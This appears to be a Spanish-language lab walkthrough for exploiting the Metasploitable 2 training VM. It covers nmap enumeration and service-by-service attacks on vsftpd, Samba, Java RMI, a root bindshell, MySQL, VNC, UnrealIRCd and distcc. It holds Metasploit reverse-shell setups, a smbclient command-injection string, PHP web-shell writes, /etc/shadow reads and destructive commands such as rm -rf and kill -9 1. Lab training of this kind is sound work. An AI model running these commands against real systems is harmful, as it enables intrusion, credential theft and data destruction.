# metasploteable2
enumeracion basica
ESCANEO
El primer paso es escanear la red: 192.168.43.0/24
nmap -sn 192.168.43.0/24
 <img width="828" height="435" alt="image" src="https://github.com/user-attachments/assets/69de3395-c3eb-47d5-bb0f-7811b15977bd" />

sudo nmap -p- --min-rate=10000 10.129.91.73
sudo nmap -p- -sC -sV -oN tmp.nmap 10.129.91.73
 <img width="962" height="414" alt="image" src="https://github.com/user-attachments/assets/66cc47f3-79c0-4a71-861b-f75454c22fcb" />

para el Puerto 21/tcp vemos que la versión es un bacdoor conocido cuya vulnerbailidad es CVE-2011-2523 
Anonymous FTP login allowed - Permite login sin contraseña
Logged in as ftp - El escaneo pudo loguearse como anónimo
abre un terminal 1
# Conéctate al FTP anónimo
ftp 192.168.43.144
Cuando pida usuario, escribe: anonymous
Cuando pida contraseña, presiona Enter (vacío)
Conéctate al FTP:
nc 192.168.43.144 21
Comandos a enviar (escribe esto, una línea a la vez):
USER :)
PASS test

# Buscar exploits para esta versión
searchsploit vsftpd 2.3.4
abre un terminal 2  
intenta conectarte al backdoor
nc 192.168.43.144 6200
Explotación con Metasploit
msfconsole
msf6 > search vsftpd
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 > show options
msf6 > set RHOSTS 192.168.43.144
msf6 > run
 
<img width="1055" height="488" alt="image" src="https://github.com/user-attachments/assets/fe0605c3-d44e-44b6-99a9-17463209de91" />

<img width="1055" height="446" alt="image" src="https://github.com/user-attachments/assets/8e51eb8f-2449-457e-9910-f40a807f29c5" />

 
PUERTO 445	
La funcionalidad MS-RPC en smbd en Samba 3.0.0 a 3.0.25rc3 permite a atacantes remotos ejecutar comandos arbitrarios a través de metacaracteres de shell que involucran la función (1) SamrChangePassword, cuando la opción smb.conf "script de mapa de nombre de usuario" está habilitada, y permite a usuarios remotos autenticados ejecutar comandos a través de metacaracteres de shell que involucran otras funciones MS-RPC en la (2) impresora remota y (3) administración de uso compartido de archivos.
Verificar si el servicio está accesible
# Probar conexión básica al puerto 445
nc -nv 192.168.43.144 445

# O con smbclient (si está instalado)
smbclient -L //192.168.43.144 -N
Enumerar recursos compartidos (shares)
# Listar todos los shares disponibles (sin contraseña)
smbclient -L //192.168.43.144 -N
# Conectarse a un share específico (ejemplo: tmp)
smbclient //192.168.43.144/tmp -N
# Una vez dentro, explora:
smb: \> ls
smb: \> help
Shares típicos de Metasploitable:
•	tmp - Temporal (escritura permitida)
•	IPC$ - Comunicación interna
•	print$ - Impresoras
•	docs - Documentos (puede haber datos interesantes)
Buscar la vulnerabilidad conocida
# Buscar exploits para Samba 3.0.20
searchsploit samba 3.0.20
Resultado esperado: Debe aparecer usermap_script
Verificar la vulnerabilidad manualmente
La vulnerabilidad permite ejecutar comandos mediante el parámetro username:
# Prueba básica - ¿Responde el servicio?
smbclient -L //192.168.43.144 -N
# Intento de comandos (puede no funcionar manualmente)
smbclient //192.168.43.144/tmp -N -c 'logon "/=`nohup id > /tmp/test`"'
Explotación con Metasploit (más confiable)
msfconsole
msf6 > search usermap
msf6 > use exploit/multi/samba/usermap_script
msf6 > show options
msf6 > set RHOSTS 192.168.43.144
msf6 > set LHOST 192.168.43.133  # TU IP
msf6 > set PAYLOAD cmd/unix/reverse_netcat
msf6 > exploit
Si funciona: Obtienes una shell como root
puerto 1524
Vulnerabilidad: Deserialización insegura / CVE-2011-3556
1. ¿Qué es Java RMI?
RMI = Remote Method Invocation (Invocación de Métodos Remotos)
Es una tecnología de Java que permite:
•	Un programa Java ejecutar métodos en otra máquina remota
•	Básicamente, es como llamar a funciones que están en otro ordenador 
Analogía: Es como tener un control remoto universal. Tu ordenador (cliente) puede apretar botones y hacer que otro ordenador (servidor) ejecute acciones, como si estuvieras sentado frente a él.
2. Versión del servicio
•	GNU Classpath grmiregistry - Implementación del registro RMI
•	Esta versión tiene vulnerabilidades CRÍTICAS de deserialización 
3. ¿Qué significa "grmiregistry"?
Es el servicio que:
•	Actúa como un "directorio telefónico" para objetos remotos
•	Le dice a los clientes dónde encontrar los servicios Java disponibles
•	Corre en el puerto 1099 por defecto

Serialización:Convertir un objeto Java en bytes para enviarlo por red
Deserialización:Reconstruir el objeto desde los bytes recibidos
El problema:	El servidor no verifica si los objetos son maliciosos
El impacto:Un atacante puede ejecutar código remoto (RCE)
Verificación manual
# Verificar que el puerto está accesible
nc -nv 192.168.43.144 1099
# Usar Nmap para más detalles
nmap -sV --script="rmi-dumpregistry" -p 1099 192.168.43.144
Buscar exploits conocidos
# Buscar exploits para Java RMI
searchsploit java rmi
# Buscar específicamente en Metasploit
msfconsole
msf6 > search java_rmi
Resultado esperado: Debe aparecer exploit/multi/misc/java_rmi_server
Explotación con Metasploit
msfconsole
msf6 > use exploit/multi/misc/java_rmi_server
msf6 > show options
msf6 > set RHOSTS 192.168.43.144
msf6 > set RPORT 1099
msf6 > set LHOST 192.168.43.133  # TU IP
msf6 > set PAYLOAD java/shell/reverse_tcp
msf6 > exploit
Explicación de la deserialización
 
<img width="489" height="515" alt="image" src="https://github.com/user-attachments/assets/c9a5ab5f-7d59-41c3-bb4e-f0fb339399ff" />

PUERTO 1524
¿Qué es un "bindshell"?
Shell: Una terminal/consola para ejecutar comandos
Bind: El servicio está "escuchando" (atado a) un puerto
Bindshell: Un servicio que te da una shell directamente al conectarte
Analogía: Es como si alguien pusiera un teléfono público gratuito en la calle, y al levantar el auricular, automáticamente estás hablando directamente con el administrador del sistema, sin contraseña ni verificación.
# Conéctate directamente al puerto 1524
nc 192.168.43.144 1524
# Ver privilegios
id  
UID = User IDentifier                      
lo que veras
uid=0(root) gid=0(root) groups=0(root)

# Ver todos los usuarios
cat /etc/passwd

# Ver contraseñas hasheadas
cat /etc/shadow

# Ver archivos del sistema
ls -la /root/

Cosas interesantes para explorar desde la shell root
# 1. Ver todos los usuarios del sistema
cat /etc/passwd | grep -v "nologin\|false"

# 2. Buscar archivos de configuración con contraseñas
grep -r "password" /etc/ 2>/dev/null

# 3. Ver historial de comandos del root
cat /root/.bash_history

# 4. Ver servicios que corren
netstat -tulpn

# 5. Ver la última vez que alguien entró
last

# 6. Crear un archivo de prueba
echo "Hola, pude entrar" > /tmp/prueba.txt

# 7. Ver el mensaje de bienvenida del sistema
cat /etc/motd

# Ya estás como root (uid=0) en el puerto 1524

# 1. Puedes leer archivos prohibidos
cat /etc/shadow          # Contraseñas hasheadas - NORMALMENTE PROHIBIDO
cat /root/.bash_history   # Historial del root
cat /var/log/auth.log     # Logs de autenticación

# 2. Puedes modificar archivos del sistema
echo "Hacker estuvo aqui" > /etc/motd  # Cambia mensaje de bienvenida

# 3. Puedes crear usuarios
useradd -m hacker
passwd hacker  # Le pones contraseña

# 4. Puedes borrar archivos de otros usuarios
rm -rf /home/devil/*

# 5. Puedes matar procesos críticos
kill -9 1  # Matar el proceso init (APAGARÍA EL SISTEMA)

# 6. Puedes instalar software (si hay internet)
apt-get update
apt-get install apache2

# 7. Puedes ver TODOS los procesos
ps auxf

# 8. Puedes conectarte a otros servicios internamente
nc localhost 3306  # Conectarte al MySQL aunque esté bloqueado externamente
 
<img width="567" height="826" alt="image" src="https://github.com/user-attachments/assets/ca795a82-a6a5-4047-b8dc-b6bc82fdb1a5" />

Puerto 3306 - MySQL 5.0.51a-3ubuntu5
 UDF Injection - La más peligrosa
¿Qué es UDF? User Defined Function - Funciones que tú creas en MySQL
El ataque:
Te conectas a MySQL (con root o usuario con CREATE FUNCTION)
Creas una función que ejecuta comandos del sistema
Usas esa función para ejecutar comandos como root

Versión del servicio
MySQL 5.0.51a-3ubuntu5 - Esta es una versión MUY ANTIGUA (2007-2008)
En seguridad, versión vieja = MUCHAS vulnerabilidades
Esta versión específica tiene varios CVEs conocidos
Protocolo
Protocol: 10 - Protocolo antiguo de MySQL (menos seguro)
Thread ID: 8
Hay 8 conexiones activas (o ha habido 8 desde que arrancó)
Podría indicar que el servicio tiene actividad


# Verificar que el puerto responde
nc -nv 192.168.43.144 3306

# Intentar conexión con MySQL client
mysql -h 192.168.56.101 -u root

# Contraseña: (vacío) o "root"
mysql-h 192.168.56.101 -u raíz --ssl=0

# Prueba la más común primero
mysql -h 192.168.43.144 -u root

# Si no funciona, prueba con contraseña
mysql -h 192.168.43.144 -u root -p
# (cuando pida contraseña, presiona Enter)
Una vez dentro (si logras entrar)
# Comandos básicos de MySQL
mysql> show databases;           # Ver todas las bases de datos
mysql> use mysql;                # Entrar a la DB del sistema
mysql> show tables;              # Ver tablas
mysql> select * from user;       # Ver usuarios y hashes
mysql> select host, user, password from user;  # Ver credenciales

# Cosas interesantes
mysql> show variables;           # Ver configuración
mysql> select @@version;         # Confirmar versión
mysql> select @@datadir;         # Donde están los datos
mysql> select @@version;
mysql> show databases;
mysql> select user();

Buscar vulnerabilidades
# Buscar exploits para MySQL 5.0
searchsploit mysql 5.0

# En Metasploit
msfconsole
msf6 > search mysql
msf6 > use auxiliary/scanner/mysql/mysql_login  # Para brute force
msf6 > use exploit/linux/mysql/mysql_yassl_getname  # Buffer overflow
msf6 > use exploit/multi/mysql/mysql_udf_payload   # UDF injection

# Ejemplo conceptual (no funciona directamente)
mysql> CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so';
mysql> SELECT sys_exec('whoami > /tmp/test.txt');

Comandos útiles dentro de MySQL
sql
-- 1. Información del sistema
select @@hostname;
select @@basedir;
select @@datadir;
select user();

-- 2. Leer archivos (si tiene FILE privilege)
select load_file('/etc/passwd');
select load_file('/etc/shadow');

-- 3. Escribir archivos (si tiene FILE privilege)
select '<?php system($_GET["cmd"]); ?>' into outfile '/var/www/shell.php';

-- 4. Ver usuarios y privilegios
select host, user, password from mysql.user;
show grants for current_user();

-- 5. Procesos corriendo
show processlist;
Explotación si tienes root en MySQL
# 1. Leer archivos del sistema (peligroso)
mysql -h 192.168.43.144 -u root -e "select load_file('/etc/shadow')"

# 2. Escribir una shell web (si hay web server)
mysql -h 192.168.43.144 -u root -e "select '<?php system($_GET[\"c\"]); ?>' into outfile '/var/www/backdoor.php'"

# 3. Con Metasploit
msfconsole
msf6 > use exploit/multi/mysql/mysql_udf_payload
msf6 > set RHOSTS 192.168.43.144
msf6 > set USERNAME root
msf6 > set PASSWORD 
msf6 > exploit
<img width="1043" height="373" alt="image" src="https://github.com/user-attachments/assets/dee65059-eeac-4d2b-9af3-a39e9bdf3660" />

 
Puerto 5900 - VNC (Virtual Network Computing) Protocol 3.3

Verificación manual
# 1. Verificar que el puerto responde
nc -nv 192.168.43.144 5900

# 2. Usar vncviewer (si está instalado)
vncviewer 192.168.43.144:5900

# 3. Usar tool de escaneo de VNC
nmap -sV --script="vnc-info,vnc-brute" -p 5900 192.168.43.144
Probar conexión con contraseñas comunes
vncviewer 192.168.43.144:5900
# Cuando pida contraseña, 
probar: password, admin, root
Ataque de fuerza bruta
# Usar hydra para brute force de VNC
hydra -P /usr/share/wordlists/rockyou.txt vnc://192.168.43.144:5900

# Usar Metasploit
msfconsole
msf6 > use auxiliary/scanner/vnc/vnc_login
msf6 > set RHOSTS 192.168.43.144
msf6 > set PASS_FILE /usr/share/wordlists/rockyou.txt
msf6 > run

# Usar ncrack
ncrack -p 5900 --user root -P rockyou.txt 192.168.43.144

msfconsole

# 1. Escanear credenciales VNC
msf6 > use auxiliary/scanner/vnc/vnc_login
msf6 > set RHOSTS 192.168.43.144
msf6 > set PASSWORD password
msf6 > run

# 2. Si encuentras contraseña, conectarte
msf6 > use auxiliary/admin/vnc/vnc_login
msf6 > set RHOST 192.168.43.144
msf6 > set PASSWORD password
msf6 > run

# 3. Versión con payload (si hay vulnerabilidad)
msf6 > use exploit/windows/vnc/ultravnc_client (no aplica aquí)


Puerto 6667 - UnrealIRCd
IRC:Internet Relay Chat - Protocolo de chat antiguo (como Discord pero de los 90s)
CVE asignado: CVE-2010-2075
¿Cómo funciona el backdoor?
Es extremadamente simple de explotar:
El backdoor revisa todo el tráfico que llega al puerto 6667
Si ve un mensaje que empieza con AB; , toma el resto y se lo pasa al sistema operativo para que lo ejecute
Verificación manual 
# Conéctate al puerto 6667 con netcat
nc 192.168.43.144 6667
# Una vez conectado, escribe:
AB; whoami
# El servidor te responderá con el resultado del comando
# Normalmente: root
Pruebas que puedes hacer manualmente:
# Después de conectar:
AB; id
AB; uname -a
AB; cat /etc/passwd
AB; ls -la /root


msfconsole
# Buscar el módulo
msf6 > search unreal_ircd_3281_backdoor
# Usarlo
msf6 > use exploit/unix/irc/unreal_ircd_3281_backdoor
# Configurar
msf6 > set RHOST 192.168.43.144
msf6 > set RPORT 6667
msf6 > set LHOST 192.168.43.133  # TU IP
msf6 > set PAYLOAD cmd/unix/reverse_perl  # o reverse_bash

# Explotar
msf6 > exploit

El backdoor estaba en el código fuente:
// Lo que pusieron los atacantes (simplificado)
#define DEBUG3_DOLOG_SYSTEM(x) system(x)
// La macro ejecutaba cualquier cosa que llegara

<img width="503" height="451" alt="image" src="https://github.com/user-attachments/assets/ba74de25-4cc6-4a86-a75c-ac49fef1c052" />

 
Para conocer nuestra IP (IP DE DESTINO). También puede usar netdiscover para escanear un rango de direcciones IP en busca del host de destino. Utilice cualquiera de los siguientes comandos:
sudo su
netdiscover -r  192.168.43.0/24
<img width="1055" height="193" alt="image" src="https://github.com/user-attachments/assets/f7b59478-0213-4c1c-8652-2e003c94927f" />

en la imagen podemos ubicar las siguiente maquinas
SOURCE:  192.168.43.133 ---> KALI
TARGET:  192.168.43.144  ---> METASPLOITABLE

Cual es el Sistema objetivo
nmap -O 192.168.43.144  
 <img width="933" height="777" alt="image" src="https://github.com/user-attachments/assets/e0e539fe-6e3c-4aad-bded-1194d157245a" />

<img width="911" height="944" alt="image" src="https://github.com/user-attachments/assets/f8975abc-6cd7-4c5d-9915-237d197fdd7c" />
<img width="793" height="151" alt="image" src="https://github.com/user-attachments/assets/ccbc4753-a24f-4008-a3d6-a12aa5012d0b" />

 

ejecutamos el siguiente comando para saber cuáles son los puertos, servicios y su versión
nmap -sV  192.168.43.144  
 

ahora vamos a escanear todo los puertos 
nmap -sV  192.168.43.144  -p-
<img width="981" height="938" alt="image" src="https://github.com/user-attachments/assets/c27a711a-6598-4b2f-97bf-f74875c486f4" />

y tambien podemos escanear solo los puertos
nmap -sV  -p21,80 192.168.43.144  
<img width="886" height="301" alt="image" src="https://github.com/user-attachments/assets/36928691-14c5-4762-a18c-f66a51167c8c" />


nmap -T4 -A -v -p- 192.168.43.144
<img width="1026" height="816" alt="image" src="https://github.com/user-attachments/assets/5396ce2c-7564-43d0-b3d4-02db1a11809a" />

con el resultado anterior hacemos un scaneo ftp
ftp 192.168.43.144
intente iniciar sesión en FTP utilizando una conexión anónima (USUARIO: Anonymous CONTRASEÑA: solo enter)
<img width="763" height="616" alt="image" src="https://github.com/user-attachments/assets/69a7db1a-767f-4bd3-8702-87ed3121bacc" />

 

el escaneo con nmap enviamos los resultados a un archivo XML o TXT.
nmap -sV -p21,80 192.168.43.144 -oA results.txt
<img width="847" height="231" alt="image" src="https://github.com/user-attachments/assets/fecbb347-4379-4289-8143-e09a8db7c541" />


Con el archivo XML o TXT podemos usar searchsploit para encontrar exploits relacionados por cada servicio.
searchsploit -x --nmap results.txt.xml

<img width="1050" height="262" alt="image" src="https://github.com/user-attachments/assets/6658ce1c-648b-45f6-a4cf-d310fb690054" />
<img width="1054" height="318" alt="image" src="https://github.com/user-attachments/assets/caaa1583-adf0-4659-b347-855f5bf3e00d" />

 

COMANDOS NSE
El Nmap Scripting Engine (NSE) es una de las características más potentes y flexibles de Nmap. Permite a los usuarios escribir (y compartir) scripts sencillos utilizando el lenguaje de programación Lua para automatizar una amplia variedad de tareas relacionadas con redes.
Estos scripts se ejecutan en paralelo con la velocidad y eficiencia que se espera de Nmap. Los usuarios pueden aprovechar el conjunto cada vez más amplio y diverso de scripts distribuidos con Nmap, o crear los suyos propios para satisfacer necesidades específicas.
Otra forma de buscar servicios vulnerables es ejecutando el script nsevuln. Para encontrar servicios vulnerables, podemos utilizar el siguiente comando:
nmap -sV -p53,6000,111,139,25,23,21,22,445,514,513,512,80,1524,1099,2121,3306,3632,5432,5900,2049,6200,6667,6697,8009,8180,8787,42605,47411,51474,52702 --script vuln 192.168.43.144



Tenemos un detalle de cada servicio, analizaremos uno de ellos: distcc
CRÍTICAS (RCE - Ejecución Remota de Comandos)
<img width="1049" height="476" alt="image" src="https://github.com/user-attachments/assets/a749e482-a4c4-4aba-a107-3deb33b9e857" />
<img width="1059" height="180" alt="image" src="https://github.com/user-attachments/assets/48c8be6e-9aa8-4f11-b289-74e1935030fd" />

Ya sabemos que este servicio es vulnerable a la vulnerabilidad CVE 2004-2687. Por lo tanto, necesitamos usar el script nse para analizar y explotar esta vulnerabilidad. Para encontrar la ubicación del script nse, utilice los siguientes comandos.
Ve a la ubicación de los scripts y busca un script para vsftpd.
locate "distcc" | grep ".nse"
<img width="781" height="141" alt="image" src="https://github.com/user-attachments/assets/b0f6773e-c1c0-405f-b93d-aa6ba0ec1654" />

ls -la /usr/share/nmap/scripts/ | grep -i vsftpd
<img width="1036" height="115" alt="image" src="https://github.com/user-attachments/assets/f301a6c3-8ff8-4df7-a68a-446798744e72" />

Abra el archivo distcc-cve2004-2687.nse y revise el uso del comando.
mousepad /usr/share/nmap/scripts/distcc-cve2004-2687.nse
<img width="707" height="611" alt="image" src="https://github.com/user-attachments/assets/ba015a5c-910b-4753-9c81-6e19724e9e60" />

También sabemos que existe un script de nmap que puede usarse para explotar esta vulnerabilidad. Por lo tanto, intentamos usar los scripts con otro comando diferente a id, usamos ifconfig.
<img width="808" height="609" alt="image" src="https://github.com/user-attachments/assets/eb6bd132-2f25-4e5a-b46e-9a91a98d96a3" />

¡Funciona!, así que necesitamos el mismo método para obtener una shell inversa con el objetivo.
Necesitamos usar tres ventanas.
En la primera ventana, debemos crear un oyente con netcat
En la segunda ventana necesitamos buscar el comando correcto en gtobin.
python3 gtfo.py nc | more

ahora lo ma importante como tenemos el Puerto 1524 el cual se está ejecutando un Bindshell
hacemos lo siguiente
nc 192.168.43.144 1524
y tenemos root

<img width="394" height="551" alt="image" src="https://github.com/user-attachments/assets/8bb9c4cf-12a8-4c8e-8819-9bb1049c2dbb" />

